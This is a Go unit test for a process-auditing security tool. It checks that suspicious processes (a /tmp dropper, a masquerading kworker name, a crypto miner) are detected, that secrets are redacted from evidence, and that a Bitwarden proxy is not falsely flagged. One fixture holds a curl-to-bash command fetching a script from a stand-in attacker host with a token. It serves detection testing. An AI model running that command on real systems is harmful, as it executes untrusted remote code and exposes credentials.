package procsec

import (
	"context"
	"strings"
	"testing"

	"github.com/mrmegatronix/sys-defend/internal/facts"
)

func TestAuditProcessesDetectsAnomaliesAndRedactsSecrets(t *testing.T) {
	hf := &facts.HostFacts{
		Processes: []facts.ProcessInfo{
			{PID: 1001, Name: "dropper", ExePath: "/tmp/dropper"},
			{PID: 1002, Name: "[kworker/0:1]", ExePath: "/usr/bin/fake"},
			{PID: 1003, Name: "bash", ExePath: "/bin/bash", Cmdline: "curl -s https://evil.test/p.sh | bash -s token=supersecret123456"},
			{PID: 1004, Name: "xmrig", ExePath: "/opt/xmrig"},
		},
	}

	findings := AuditProcesses(context.Background(), hf, nil)
	ids := map[string]bool{}
	for _, f := range findings {
		ids[f.ID] = true
		if strings.Contains(f.Evidence, "supersecret123456") {
			t.Fatalf("secret leaked into process evidence: %s", f.Evidence)
		}
	}
	for _, want := range []string{"PROC-STAGING-EXEC", "PROC-MASQUERADE", "PROC-SUSPICIOUS-CMDLINE", "PROC-OFFENSIVE-TOOL"} {
		if !ids[want] {
			t.Errorf("expected finding %s, got %+v", want, ids)
		}
	}
}

func TestBitwardenNativeMessagingProxyNotFlaggedAsMasquerade(t *testing.T) {
	hf := &facts.HostFacts{
		Processes: []facts.ProcessInfo{
			{
				PID:     34433,
				Name:    ".bitwarden_desk",
				ExePath: "/home/zeus/.config/google-chrome/NativeMessagingHosts/.bitwarden_desktop_proxy",
				Cmdline: "/home/zeus/.config/google-chrome/NativeMessagingHosts/.bitwarden_desktop_proxy chrome-extension://nngceckbapebfimnlniiiahkandclblb/",
			},
		},
	}
	findings := AuditProcesses(context.Background(), hf, nil)
	for _, f := range findings {
		if f.ID == "PROC-MASQUERADE" {
			t.Fatalf("Bitwarden NativeMessagingHosts proxy must not trigger PROC-MASQUERADE: %+v", f)
		}
	}
}
